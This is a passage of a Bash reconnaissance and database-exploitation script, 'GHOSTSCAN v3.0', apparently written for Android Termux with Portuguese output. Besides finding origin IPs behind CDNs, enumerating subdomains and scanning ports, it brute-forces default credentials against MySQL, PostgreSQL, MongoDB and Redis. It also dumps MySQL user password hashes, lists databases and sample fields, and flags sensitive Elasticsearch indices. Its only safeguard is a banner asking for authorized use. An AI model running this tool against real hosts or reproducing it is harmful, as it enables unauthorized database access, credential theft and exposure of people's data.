#!/bin/bash

# ================================================================
#   GHOSTSCAN v3.0 - RECONHECIMENTO AVANÇADO + DB EXPLOITATION
#   Para Termux (Android)
#   Uso: bash ghostscan.sh <domínio ou IP>
#   ⚠️  USE APENAS EM SISTEMAS COM AUTORIZAÇÃO
# ================================================================

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
WHITE='\033[1;37m'
ORANGE='\033[38;5;214m'
BOLD='\033[1m'
DIM='\033[2m'
BLINK='\033[5m'
NC='\033[0m'

TARGET=""
IP=""
PROTO="https"
LOG_FILE=""
START_TIME=$(date +%s)
VULN_COUNT=0
OPEN_PORTS=()
DB_PORTS=()
declare -A VULN_URLS

banner() {
  clear
  echo -e "${RED}${BOLD}"
  cat << 'EOF'
   ██████  ██   ██  ██████  ███████ ████████ ███████  ██████  █████  ███    ██
  ██       ██   ██ ██    ██ ██         ██    ██      ██      ██   ██ ████   ██
  ██   ███ ███████ ██    ██ ███████    ██    ███████ ██      ███████ ██ ██  ██
  ██    ██ ██   ██ ██    ██      ██    ██         ██ ██      ██   ██ ██  ██ ██
   ██████  ██   ██  ██████  ███████    ██    ███████  ██████ ██   ██ ██   ████
EOF
  echo -e "${NC}"
  echo -e "  ${CYAN}${BOLD}           ★ DATABASE HUNTER + FULL RECON v3.0 ★${NC}"
  echo -e "  ${DIM}  Subdomínios • IPs ocultos • DB Vuln • URL Exploit • WAF${NC}"
  echo -e "  ${RED}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
  echo -e "  ${YELLOW}  ⚠  USE APENAS EM SISTEMAS QUE VOCÊ TEM AUTORIZAÇÃO  ⚠${NC}"
  echo -e "  ${RED}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}\n"
}

section() {
  echo -e "\n${BLUE}${BOLD}╔══════════════════════════════════════════════════════════════╗${NC}"
  echo -e "${BLUE}${BOLD}║  ◈  $1${NC}"
  echo -e "${BLUE}${BOLD}╚══════════════════════════════════════════════════════════════╝${NC}"
}

vuln_alert() {
  VULN_COUNT=$((VULN_COUNT+1))
  echo -e "\n  ${RED}${BOLD}${BLINK}╔══[ VULNERABILIDADE CRÍTICA ENCONTRADA ]══╗${NC}"
  echo -e "  ${RED}${BOLD}  ⚡ $1${NC}"
  echo -e "  ${RED}${BOLD}╚══════════════════════════════════════════╝${NC}"
  log "[VULN] $1"
}

url_found() {
  echo -e "  ${ORANGE}${BOLD}  🔗 URL: $1${NC}"
  log "[URL] $1"
}

info()  { echo -e "  ${GREEN}[+]${NC} $1"; }
warn()  { echo -e "  ${YELLOW}[!]${NC} $1"; }
err()   { echo -e "  ${RED}[-]${NC} $1"; }
found() { echo -e "  ${MAGENTA}[★]${NC} ${BOLD}$1${NC}"; }
label() { echo -e "  ${CYAN}[→]${NC} $1"; }
log()   { echo "$(date '+%H:%M:%S') $1" >> "$LOG_FILE" 2>/dev/null; }

# ══════════════════════════════════════════════════════════════
# INSTALL DEPS
# ══════════════════════════════════════════════════════════════
install_deps() {
  section "VERIFICANDO E INSTALANDO DEPENDÊNCIAS"
  local PKGS=("curl" "dnsutils" "whois" "nmap" "traceroute" "openssl-tool" "python" "python-pip" "jq" "netcat-openbsd" "ncat" "postgresql-client" "redis")
  for pkg in "${PKGS[@]}"; do
    if ! command -v "${pkg%%-*}" &>/dev/null; then
      warn "Instalando: $pkg"
      pkg install -y "$pkg" &>/dev/null && info "OK: $pkg" || warn "Falhou: $pkg (continuando...)"
    else
      info "OK: ${pkg}"
    fi
  done

  # Python libs
  pip install pymongo pymysql requests psycopg2-binary redis 2>/dev/null | tail -1

  info "Dependências verificadas!"
}

# ══════════════════════════════════════════════════════════════
# 1. RESOLUÇÃO DE IP
# ══════════════════════════════════════════════════════════════
resolve_ip() {
  section "RESOLUÇÃO DE IP E DNS"

  IP=$(dig +short "$TARGET" A 2>/dev/null | grep -E '^[0-9]+\.' | head -1)
  [ -z "$IP" ] && IP=$(nslookup "$TARGET" 2>/dev/null | awk '/^Address: /{print $2}' | grep -v ':' | tail -1)
  [ -z "$IP" ] && IP="$TARGET"

  found "IP Principal: $IP"
  log "IP: $IP"

  echo ""
  info "Todos registros A:"
  dig +short "$TARGET" A 2>/dev/null | grep -E '^[0-9]+\.' | while read -r r; do label "$r"; done

  info "IPv6 (AAAA):"
  dig +short "$TARGET" AAAA 2>/dev/null | while read -r r; do label "$r"; done

  PTR=$(dig +short -x "$IP" 2>/dev/null)
  [ -n "$PTR" ] && info "PTR (Reverse): $PTR"

  info "ASN / BGP:"
  ASN=$(curl -s "https://api.bgpview.io/ip/$IP" --max-time 8 2>/dev/null | python3 -c "
import sys,json
try:
  d=json.load(sys.stdin)
  for p in d.get('data',{}).get('prefixes',[])[:2]:
    asn=p.get('asn',{})
    print(f\"  ASN{asn.get('asn','?')} | {asn.get('name','?')} | {asn.get('country_code','?')} | Prefixo: {p.get('prefix','?')}\")
except: pass
" 2>/dev/null)
  [ -n "$ASN" ] && echo -e "${GREEN}$ASN${NC}"
}

# ══════════════════════════════════════════════════════════════
# 2. IP REAL / BYPASS CDN
# ══════════════════════════════════════════════════════════════
find_real_ip() {
  section "DETECÇÃO DE IP REAL / BYPASS CDN / CLOUDFLARE"

  CF=$(curl -sI --max-time 8 "https://$TARGET" 2>/dev/null | grep -i "cf-ray\|cloudflare\|x-sucuri\|x-cdn\|incapsula")
  [ -n "$CF" ] && found "CDN/WAF detectado: $(echo $CF | head -1)"

  info "Técnica 1: Histórico DNS via HackerTarget..."
  HT=$(curl -s "https://api.hackertarget.com/hostsearch/?q=$TARGET" --max-time 10 2>/dev/null)
  [ -n "$HT" ] && echo -e "${GREEN}$HT${NC}" | head -20

  info "Técnica 2: ViewDNS - IPs históricos..."
  VDNS=$(curl -s "https://viewdns.info/iphistory/?domain=$TARGET" --max-time 10 2>/dev/null | grep -oE '[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}' | sort -u | head -10)
  [ -n "$VDNS" ] && echo "$VDNS" | while read -r r; do label "Histórico: $r"; done

  info "Técnica 3: crt.sh IPs..."
  CRT_IPS=$(curl -s "https://crt.sh/?q=%25.$TARGET&output=json" --max-time 12 2>/dev/null | python3 -c "
import sys,json,subprocess
try:
  data=json.load(sys.stdin)
  subs=set()
  for d in data:
    for s in d.get('name_value','').split('\n'):
      s=s.strip().lstrip('*.')
      if '$TARGET' in s: subs.add(s)
  for s in list(subs)[:15]:
    import subprocess
    r=subprocess.run(['dig','+short',s,'A'],capture_output=True,text=True)
    ip=r.stdout.strip().split('\n')[0]
    if ip and ip!='$IP': print(f'{s} → {ip}')
except: pass
" 2>/dev/null)
  [ -n "$CRT_IPS" ] && found "IPs diferentes via crt.sh:" && echo -e "${MAGENTA}$CRT_IPS${NC}"

  info "Técnica 4: MX pode revelar IP real..."
  dig +short "$TARGET" MX 2>/dev/null | awk '{print $2}' | while read -r mx; do
    MX_IP=$(dig +short "$mx" A 2>/dev/null | head -1)
    [ -n "$MX_IP" ] && [ "$MX_IP" != "$IP" ] && found "MX ($mx) → $MX_IP (IP diferente!)"
  done

  info "Técnica 5: Subdomínios que vazam IP real..."
  for sub in direct origin cpanel webmail mail ftp smtp pop imap dev staging test admin api vpn ssh old beta server1 server2; do
    SUB_IP=$(dig +short "$sub.$TARGET" A 2>/dev/null | grep -E '^[0-9]+\.' | head -1)
    if [ -n "$SUB_IP" ] && [ "$SUB_IP" != "$IP" ]; then
      vuln_alert "IP REAL ENCONTRADO via subdomínio: $sub.$TARGET → $SUB_IP"
    fi
  done
}

# ══════════════════════════════════════════════════════════════
# 3. SUBDOMÍNIOS
# ══════════════════════════════════════════════════════════════
enum_subdomains() {
  section "ENUMERAÇÃO DE SUBDOMÍNIOS"

  found "crt.sh (Certificate Transparency):"
  CRT=$(curl -s "https://crt.sh/?q=%25.$TARGET&output=json" --max-time 15 2>/dev/null | python3 -c "
import sys,json
try:
  data=json.load(sys.stdin)
  subs=set()
  for d in data:
    for s in d.get('name_value','').split('\n'):
      s=s.strip().lstrip('*.')
      if '$TARGET' in s: subs.add(s)
  for s in sorted(subs): print(s)
except: pass
" 2>/dev/null)

  if [ -n "$CRT" ]; then
    echo "$CRT" | head -50 | while read -r sub; do
      SUB_IP=$(dig +short "$sub" A 2>/dev/null | grep -E '^[0-9]+\.' | head -1)
      [ -n "$SUB_IP" ] && printf "  ${GREEN}%-50s → %s${NC}\n" "$sub" "$SUB_IP" || printf "  ${DIM}%-50s → (sem IP)${NC}\n" "$sub"
    done
    info "Total crt.sh: $(echo "$CRT" | wc -l) subdomínios"
  fi

  found "Brute Force DNS (200 wordlist):"
  WORDLIST=(www mail ftp admin api dev staging test beta old new vpn ssh remote cdn static assets images media docs blog shop store forum support help portal dashboard login secure backup mx smtp pop imap webmail cpanel whm direct origin server server1 server2 server3 ns ns1 ns2 ns3 db database redis mongo elastic kibana jenkins ci git gitlab github jira confluence mysql postgres mssql oracle mongodb cassandra couchdb neo4j influx rabbitmq kafka zookeeper hadoop spark presto solr memcached clickhouse timescale vault consul nomad puppet ansible chef terraform grafana prometheus alertmanager pushgateway loki tempo jaeger zipkin wp-content uploads files m mobile wap status health ping metrics actuator app1 app2 staging1 staging2 prod production live preview demo sandbox qa uat internal intranet extranet partner b2b b2c api1 api2 apiv1 apiv2 apiv3 graphql gql rest soap webhook cdn1 cdn2 assets1 assets2 img1 img2 download downloads stream video audio music pdf report reports analytics tracking pixel ads adserver smtp1 smtp2 relay bounce newsletter email mail1 mail2 mail3 exchange autodiscover msoid sip voip pbx crm erp pos checkout payment billing invoice account accounts user users auth sso oauth oauth2 openid ldap active-directory radius proxy squid firewall gateway router switch hub nat tunnel vpn1 vpn2 openvpn ipsec l2tp pptp)

  FOUND_SUBS=0
  for sub in "${WORDLIST[@]}"; do
    SUB_IP=$(dig +short "$sub.$TARGET" A 2>/dev/null | grep -E '^[0-9]+\.' | head -1)
    if [ -n "$SUB_IP" ]; then
      found "ATIVO: $sub.$TARGET → $SUB_IP"
      FOUND_SUBS=$((FOUND_SUBS+1))
    fi
  done
  info "Brute force: $FOUND_SUBS subdomínios encontrados"

  found "AlienVault OTX:"
  curl -s "https://otx.alienvault.com/api/v1/indicators/domain/$TARGET/passive_dns" --max-time 10 2>/dev/null | python3 -c "
import sys,json
try:
  d=json.load(sys.stdin)
  seen=set()
  for r in d.get('passive_dns',[]):
    h=r.get('hostname',''); ip=r.get('address','')
    if h and h not in seen:
      seen.add(h); print(f'  {h} → {ip}')
except: pass
" 2>/dev/null | head -30
}

# ══════════════════════════════════════════════════════════════
# 4. GEOLOCALIZAÇÃO
# ══════════════════════════════════════════════════════════════
geoip() {
  section "GEOLOCALIZAÇÃO AVANÇADA"
  GEO=$(curl -s "http://ip-api.com/json/$IP?fields=status,country,countryCode,regionName,city,district,zip,lat,lon,timezone,isp,org,as,asname,reverse,mobile,proxy,hosting" 2>/dev/null)
  python3 -c "
import json,sys
d=json.loads('$GEO'.replace(\"'\",\"'\") if True else '{}')
" 2>/dev/null || true

  GEO=$(curl -s "http://ip-api.com/json/$IP?fields=status,country,countryCode,regionName,city,district,zip,lat,lon,timezone,isp,org,as,asname,reverse,mobile,proxy,hosting" 2>/dev/null)
  echo "$GEO" | python3 -c "
import sys,json
try:
  d=json.load(sys.stdin)
  m={
    'País':d.get('country',''), 'Código':d.get('countryCode',''),
    'Região':d.get('regionName',''), 'Cidade':d.get('city',''),
    'Bairro':d.get('district',''), 'CEP':d.get('zip',''),
    'Latitude':str(d.get('lat','')), 'Longitude':str(d.get('lon','')),
    'Fuso':d.get('timezone',''), 'ISP':d.get('isp',''),
    'Org':d.get('org',''), 'AS':d.get('as',''),
    'ASName':d.get('asname',''), 'Reverse':d.get('reverse',''),
    'Mobile?':str(d.get('mobile','')), 'Proxy/VPN?':str(d.get('proxy','')),
    'Hosting?':str(d.get('hosting',''))
  }
  for k,v in m.items():
    if v and v!='False': print(f'  {k:<15}: {v}')
  lat=d.get('lat',''); lon=d.get('lon','')
  if lat: print(f'  Maps: https://www.google.com/maps?q={lat},{lon}')
except Exception as e: print(f'Erro: {e}')
" 2>/dev/null

  info "ipinfo.io:"
  curl -s "https://ipinfo.io/$IP/json" --max-time 8 2>/dev/null | python3 -c "
import sys,json
try:
  d=json.load(sys.stdin)
  for k,v in d.items():
    if isinstance(v,str) and v and k not in ['readme']: print(f'  {k:<15}: {v}')
except: pass
" 2>/dev/null
}

# ══════════════════════════════════════════════════════════════
# 5. SCAN DE PORTAS COMPLETO + BANNER GRABBING
# ══════════════════════════════════════════════════════════════
port_scan_full() {
  section "SCAN DE PORTAS AVANÇADO + BANNER GRABBING"

  declare -A PORT_NAMES=(
    [21]="FTP" [22]="SSH" [23]="Telnet" [25]="SMTP"
    [53]="DNS" [80]="HTTP" [110]="POP3" [111]="RPCbind"
    [135]="MSRPC" [139]="NetBIOS" [143]="IMAP" [389]="LDAP"
    [443]="HTTPS" [445]="SMB" [465]="SMTPS" [512]="RSH"
    [513]="Rlogin" [514]="Syslog" [587]="SMTP-Sub" [631]="IPP"
    [636]="LDAPS" [873]="rsync" [993]="IMAPS" [995]="POP3S"
    [1080]="SOCKS5" [1194]="OpenVPN" [1433]="MSSQL" [1521]="Oracle"
    [1883]="MQTT" [2049]="NFS" [2082]="cPanel" [2083]="cPanel-SSL"
    [2181]="Zookeeper" [2222]="SSH-alt" [2375]="Docker-API"
    [2376]="Docker-SSL" [3000]="Grafana/Node" [3128]="Squid-Proxy"
    [3306]="MySQL" [3389]="RDP" [3690]="SVN" [4369]="EPMD-Erlang"
    [4444]="Metasploit" [4848]="GlassFish" [5000]="Flask/UPnP"
    [5432]="PostgreSQL" [5601]="Kibana" [5672]="RabbitMQ"
    [5900]="VNC" [5984]="CouchDB" [6379]="Redis"
    [6443]="Kubernetes-API" [7000]="Cassandra" [7001]="Cassandra-SSL"
    [7070]="JBoss" [7200]="GraphDB" [7474]="Neo4j"
    [7687]="Neo4j-Bolt" [8000]="HTTP-alt" [8069]="Odoo"
    [8080]="HTTP-Proxy/Tomcat" [8081]="HTTP-alt2" [8086]="InfluxDB"
    [8088]="InfluxDB-alt" [8161]="ActiveMQ-Web" [8443]="HTTPS-alt"
    [8529]="ArangoDB" [8888]="Jupyter" [9000]="SonarQube/PHP-FPM"
    [9042]="Cassandra-CQL" [9090]="Prometheus" [9092]="Kafka"
    [9160]="Cassandra-Thrift" [9200]="Elasticsearch"
    [9300]="Elastic-Cluster" [9418]="Git" [10000]="Webmin"
    [11211]="Memcached" [15672]="RabbitMQ-Web" [16379]="Redis-Cluster"
    [17017]="MongoDB-alt" [19000]="Cassandra-alt" [19160]="Cassandra-alt2"
    [27017]="MongoDB" [27018]="MongoDB-Shard" [27019]="MongoDB-Config"
    [28015]="RethinkDB" [28017]="MongoDB-Web" [29015]="RethinkDB-Cluster"
    [50000]="SAP" [50070]="Hadoop-HDFS" [60010]="HBase"
  )

  found "Testando ${#PORT_NAMES[@]} portas em $IP..."
  echo -e "  ${DIM}Aguarde...${NC}\n"

  for port in $(echo "${!PORT_NAMES[@]}" | tr ' ' '\n' | sort -n); do
    SERVICE="${PORT_NAMES[$port]}"
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      found "ABERTA [$port] → $SERVICE"
      OPEN_PORTS+=("$port:$SERVICE")
      log "PORTA ABERTA: $port ($SERVICE)"

      # Banner grab
      BANNER=$(echo -e "\r\n" | nc -w 2 "$IP" "$port" 2>/dev/null | head -3 | strings | head -1)
      [ -n "$BANNER" ] && label "  Banner: ${BANNER:0:100}"
    fi
  done

  echo ""
  info "Total portas abertas: ${#OPEN_PORTS[@]}"
  for p in "${OPEN_PORTS[@]}"; do label "$p"; done
}

# ══════════════════════════════════════════════════════════════
# 6. ANÁLISE DE BANCO DE DADOS VULNERÁVEL ← NÚCLEO PRINCIPAL
# ══════════════════════════════════════════════════════════════
database_hunt() {
  section "DATABASE HUNTER - VARREDURA E EXPLORAÇÃO"

  echo -e "  ${RED}${BOLD}Iniciando caça a bancos de dados expostos/vulneráveis...${NC}\n"

  # ── MySQL / MariaDB ───────────────────────────────────────
  for port in 3306 3307 3308 33060; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("mysql:$port")
      found "MySQL/MariaDB detectado na porta $port"

      # Tenta conexão sem senha
      MYSQL_ANON=$(python3 -c "
import socket,struct,time
try:
  s=socket.socket()
  s.settimeout(5)
  s.connect(('$IP',$port))
  data=s.recv(1024)
  banner=data[5:].decode('latin-1','ignore')
  print('BANNER:',banner[:80])
  s.close()
except Exception as e: print('ERR:',e)
" 2>/dev/null)
      label "Resposta: $MYSQL_ANON"

      # Tenta login sem senha
      MYSQL_NOPASS=$(timeout 5 mysql -h "$IP" -P "$port" -u root --password="" -e "SHOW DATABASES;" 2>/dev/null)
      if [ -n "$MYSQL_NOPASS" ]; then
        vuln_alert "MYSQL SEM SENHA! Host: $IP Porta: $port"
        url_found "mysql://root:@$IP:$port/"
        VULN_URLS["mysql_$port"]="mysql://root:@$IP:$port/"
        echo -e "  ${RED}Databases encontrados:${NC}"
        echo "$MYSQL_NOPASS" | while read -r db; do label "$db"; done

        # Dump de usuários
        USERS=$(timeout 5 mysql -h "$IP" -P "$port" -u root --password="" -e "SELECT user,host,authentication_string FROM mysql.user;" 2>/dev/null)
        [ -n "$USERS" ] && found "USUÁRIOS MySQL:" && echo -e "${RED}$USERS${NC}"
      fi

      # Testa usuários comuns
      for user in root admin administrator mysql user test guest backup sa; do
        for pass in "" "root" "mysql" "admin" "password" "123456" "toor" "pass" "test" "db" "secret" "changeme" "letmein"; do
          ATTEMPT=$(timeout 3 mysql -h "$IP" -P "$port" -u "$user" --password="$pass" -e "SELECT 1;" 2>/dev/null)
          if [ -n "$ATTEMPT" ]; then
            vuln_alert "MYSQL LOGIN FUNCIONOU! user=$user pass='$pass' em $IP:$port"
            url_found "mysql://$user:$pass@$IP:$port/"
            VULN_URLS["mysql_${port}_$user"]="mysql://$user:$pass@$IP:$port/"
            DBS=$(timeout 3 mysql -h "$IP" -P "$port" -u "$user" --password="$pass" -e "SHOW DATABASES;" 2>/dev/null)
            [ -n "$DBS" ] && echo -e "${RED}$DBS${NC}"
            break 2
          fi
        done
      done
    fi
  done

  # ── PostgreSQL ────────────────────────────────────────────
  for port in 5432 5433 5434; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("postgres:$port")
      found "PostgreSQL detectado na porta $port"

      for user in postgres admin root administrator superuser pgsql; do
        for pass in "" "postgres" "admin" "password" "123456" "root" "secret" "changeme" "letmein" "pgsql"; do
          PG=$(timeout 4 psql -h "$IP" -p "$port" -U "$user" -c "\l" 2>/dev/null)
          if [ -n "$PG" ]; then
            vuln_alert "POSTGRESQL VULNERÁVEL! user=$user pass='$pass' em $IP:$port"
            url_found "postgresql://$user:$pass@$IP:$port/postgres"
            VULN_URLS["pg_$port"]="postgresql://$user:$pass@$IP:$port/postgres"
            echo -e "${RED}$PG${NC}"
            break 2
          fi
          PGPASSWORD="$pass" timeout 4 psql -h "$IP" -p "$port" -U "$user" -c "\l" &>/dev/null && {
            vuln_alert "POSTGRESQL VULNERÁVEL! user=$user pass='$pass'"
            url_found "postgresql://$user:$pass@$IP:$port/postgres"
            break 2
          }
        done
      done
    fi
  done

  # ── MongoDB ───────────────────────────────────────────────
  for port in 27017 27018 27019 27020; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("mongodb:$port")
      found "MongoDB detectado na porta $port"

      # MongoDB sem auth é acesso total
      MONGO_TEST=$(python3 -c "
import socket,struct
try:
  s=socket.socket()
  s.settimeout(5)
  s.connect(('$IP',$port))
  # OP_QUERY para listDatabases
  msg=b'\x3f\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xd4\x07\x00\x00\x00\x00\x00\x00admin.\$cmd\x00\x00\x00\x00\x00\xff\xff\xff\xff\x13\x00\x00\x00\x10listDatabases\x00\x01\x00\x00\x00\x00'
  header=struct.pack('<iiii',len(msg),1,0,2004)
  s.send(header+msg[16:])
  resp=s.recv(4096)
  if len(resp)>10:
    print('OPEN_NOAUTH')
  s.close()
except Exception as e:
  print(f'ERR:{e}')
" 2>/dev/null)

      if echo "$MONGO_TEST" | grep -q "OPEN_NOAUTH"; then
        vuln_alert "MONGODB SEM AUTENTICAÇÃO! $IP:$port"
        url_found "mongodb://$IP:$port/"
        VULN_URLS["mongo_$port"]="mongodb://$IP:$port/"

        # Tenta listar databases via Python pymongo
        MONGO_DBS=$(python3 -c "
try:
  from pymongo import MongoClient
  c=MongoClient('$IP',$port,serverSelectionTimeoutMS=4000)
  dbs=c.list_database_names()
  for db in dbs:
    cols=c[db].list_collection_names()
    print(f'  DB: {db} | Collections: {cols}')
    for col in cols[:3]:
      count=c[db][col].count_documents({})
      sample=list(c[db][col].find({}).limit(1))
      keys=list(sample[0].keys()) if sample else []
      print(f'    → {col}: {count} documentos | Campos: {keys}')
  c.close()
except Exception as e: print(f'pymongo: {e}')
" 2>/dev/null)
        [ -n "$MONGO_DBS" ] && echo -e "${RED}$MONGO_DBS${NC}"

        # URL para ferramentas
        label "Conectar: mongo --host $IP --port $port"
        label "Web GUI : Instale MongoDB Compass ou NoSQLBooster"
      else
        # Testa credenciais
        python3 -c "
try:
  from pymongo import MongoClient
  from pymongo.errors import OperationFailure
  users=[('admin',''),('admin','admin'),('admin','password'),('root','root'),('mongo','mongo')]
  for u,p in users:
    try:
      c=MongoClient(f'mongodb://{u}:{p}@$IP:$port/',serverSelectionTimeoutMS=3000)
      c.server_info()
      print(f'VULN:{u}:{p}')
      c.close()
      break
    except: pass
except: pass
" 2>/dev/null | grep "VULN" | while read -r line; do
          CREDS=$(echo "$line" | cut -d: -f2,3)
          USER=$(echo "$CREDS" | cut -d: -f1)
          PASS=$(echo "$CREDS" | cut -d: -f2)
          vuln_alert "MONGODB LOGIN! user=$USER pass=$PASS"
          url_found "mongodb://$USER:$PASS@$IP:$port/"
        done
      fi
    fi
  done

  # ── Redis ─────────────────────────────────────────────────
  for port in 6379 6380 6381 16379; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("redis:$port")
      found "Redis detectado na porta $port"

      REDIS_PING=$(echo -e "PING\r\n" | nc -w 3 "$IP" "$port" 2>/dev/null)
      if echo "$REDIS_PING" | grep -qi "PONG\|+PONG"; then
        vuln_alert "REDIS SEM AUTENTICAÇÃO! $IP:$port"
        url_found "redis://$IP:$port/"
        VULN_URLS["redis_$port"]="redis://$IP:$port/"

        # Coleta informações
        INFO=$(echo -e "INFO server\r\nINFO keyspace\r\nCONFIG GET dir\r\nCONFIG GET dbfilename\r\n" | nc -w 3 "$IP" "$port" 2>/dev/null | strings | grep -E "redis_version|os:|config_file|used_memory_human|connected_clients|db[0-9]:|dir|dbfilename")
        [ -n "$INFO" ] && found "Informações Redis:" && echo -e "${RED}$INFO${NC}"

        # Número de keys
        KEYS=$(echo -e "DBSIZE\r\n" | nc -w 2 "$IP" "$port" 2>/dev/null | strings)
        [ -n "$KEYS" ] && label "Total de chaves: $KEYS"

        # Tenta RCE via configuração maliciosa (apenas detecta)
        CONFIG_DIR=$(echo -e "CONFIG GET dir\r\n" | nc -w 2 "$IP" "$port" 2>/dev/null | strings | grep -v "dir" | head -1)
        [ -n "$CONFIG_DIR" ] && warn "Dir configurada: $CONFIG_DIR (risco de escrita em disco)"

        label "Acesso: redis-cli -h $IP -p $port"
      else
        # Testa senha
        for pass in "" "redis" "admin" "password" "123456" "root" "secret" "foobared" "changeme"; do
          AUTH_RESP=$(echo -e "AUTH $pass\r\nPING\r\n" | nc -w 2 "$IP" "$port" 2>/dev/null)
          if echo "$AUTH_RESP" | grep -qi "PONG"; then
            vuln_alert "REDIS COM SENHA FRACA! pass='$pass' em $IP:$port"
            url_found "redis://:$pass@$IP:$port/"
            VULN_URLS["redis_auth_$port"]="redis://:$pass@$IP:$port/"
            break
          fi
        done
      fi
    fi
  done

  # ── Elasticsearch ─────────────────────────────────────────
  for port in 9200 9201 9202; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("elastic:$port")
      found "Elasticsearch detectado na porta $port"

      ES_INFO=$(curl -s --max-time 5 "http://$IP:$port/" 2>/dev/null)
      if echo "$ES_INFO" | grep -q '"cluster_name"\|"version"'; then
        vuln_alert "ELASTICSEARCH ABERTO SEM AUTH! $IP:$port"
        url_found "http://$IP:$port/_cat/indices?v"
        VULN_URLS["elastic_$port"]="http://$IP:$port/"

        ES_VER=$(echo "$ES_INFO" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('version',{}).get('number','?'))" 2>/dev/null)
        label "Versão: $ES_VER"

        # Lista índices
        INDICES=$(curl -s --max-time 5 "http://$IP:$port/_cat/indices?v&h=index,docs.count,store.size" 2>/dev/null | head -20)
        found "Índices Elasticsearch:"
        echo -e "${RED}$INDICES${NC}"
        url_found "http://$IP:$port/_cat/indices?v"
        url_found "http://$IP:$port/_cat/nodes?v"
        url_found "http://$IP:$port/_cluster/health?pretty"

        # Verifica índices sensíveis
        echo "$INDICES" | grep -iE "user|password|credential|log|audit|access|payment|card|ssn|email|customer|private|secret" | while read -r idx; do
          IDX_NAME=$(echo "$idx" | awk '{print $1}')
          vuln_alert "ÍNDICE SENSÍVEL: $IDX_NAME"
          url_found "http://$IP:$port/$IDX_NAME/_search?size=5&pretty"
        done
      fi
    fi
  done

  # ── Kibana ────────────────────────────────────────────────
  for port in 5601 5602; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("kibana:$port")
      found "Kibana detectado na porta $port"

      KIB=$(curl -s --max-time 5 "http://$IP:$port/api/status" 2>/dev/null)
      if echo "$KIB" | grep -qi "kibana\|version"; then
        vuln_alert "KIBANA EXPOSTO! $IP:$port"
        url_found "http://$IP:$port/"
        VULN_URLS["kibana_$port"]="http://$IP:$port/"
        KIB_VER=$(echo "$KIB" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('version',{}).get('number','?'))" 2>/dev/null)
        label "Kibana versão: $KIB_VER"
      fi
    fi
  done

  # ── CouchDB ───────────────────────────────────────────────
  for port in 5984 5985 5986; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("couchdb:$port")
      found "CouchDB detectado na porta $port"

      COUCH=$(curl -s --max-time 5 "http://$IP:$port/" 2>/dev/null)
      if echo "$COUCH" | grep -qi "couchdb\|Welcome"; then
        vuln_alert "COUCHDB ABERTO! $IP:$port"
        url_found "http://$IP:$port/_all_dbs"
        VULN_URLS["couch_$port"]="http://$IP:$port/"

        DBS=$(curl -s --max-time 5 "http://$IP:$port/_all_dbs" 2>/dev/null)
        found "Databases CouchDB: $DBS"
        url_found "http://$IP:$port/_utils/ (Fauxton UI)"
        url_found "http://$IP:$port/_all_dbs"
      fi
    fi
  done

  # ── Memcached ─────────────────────────────────────────────
  if (echo >/dev/tcp/$IP/11211) 2>/dev/null; then
    DB_PORTS+=("memcached:11211")
    found "Memcached detectado na porta 11211"

    MEM=$(echo -e "stats\r\n" | nc -w 3 "$IP" 11211 2>/dev/null | head -10)
    if [ -n "$MEM" ]; then
      vuln_alert "MEMCACHED EXPOSTO SEM AUTENTICAÇÃO! $IP:11211"
      url_found "memcached://$IP:11211 (use: telnet $IP 11211)"
      VULN_URLS["memcached_11211"]="memcached://$IP:11211"
      found "Informações Memcached:"
      echo -e "${RED}$MEM${NC}"

      # Dumpa keys
      KEYS=$(echo -e "stats items\r\n" | nc -w 2 "$IP" 11211 2>/dev/null | grep -oP '(?<=items:)\d+' | sort -u | head -5)
      [ -n "$KEYS" ] && warn "Slabs com dados: $KEYS"
    fi
  fi

  # ── MSSQL ─────────────────────────────────────────────────
  for port in 1433 1434 1435; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("mssql:$port")
      found "Microsoft SQL Server detectado na porta $port"
      url_found "mssql://sa:@$IP:$port/ (tente com: sqlcmd -S $IP,$port -U sa)"
      VULN_URLS["mssql_$port"]="mssql://$IP:$port/"

      # Verifica banner
      MSSQL_BANNER=$(echo "" | nc -w 3 "$IP" "$port" 2>/dev/null | strings | head -3)
      [ -n "$MSSQL_BANNER" ] && label "Banner MSSQL: $MSSQL_BANNER"
      warn "Tente: sqlcmd -S $IP,$port -U sa -P '' (login sem senha)"
      warn "Tente: sqlcmd -S $IP,$port -U sa -P 'sa'"
    fi
  done

  # ── Oracle ────────────────────────────────────────────────
  if (echo >/dev/tcp/$IP/1521) 2>/dev/null; then
    DB_PORTS+=("oracle:1521")
    found "Oracle Database detectado na porta 1521"
    url_found "oracle://$IP:1521/ (tente com sqlplus)"
    VULN_URLS["oracle_1521"]="oracle://$IP:1521/"
    warn "Tente: sqlplus system/manager@$IP:1521/XE"
    warn "Tente: sqlplus sys/change_on_install@$IP:1521/XE as sysdba"
  fi

  # ── Cassandra ─────────────────────────────────────────────
  for port in 9042 9142 9160; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("cassandra:$port")
      found "Apache Cassandra detectado na porta $port"
      url_found "cassandra://$IP:$port/ (use: cqlsh $IP $port)"
      VULN_URLS["cassandra_$port"]="cassandra://$IP:$port/"

      CASS=$(echo "" | nc -w 3 "$IP" "$port" 2>/dev/null | strings | head -3)
      [ -n "$CASS" ] && label "Banner: $CASS"
    fi
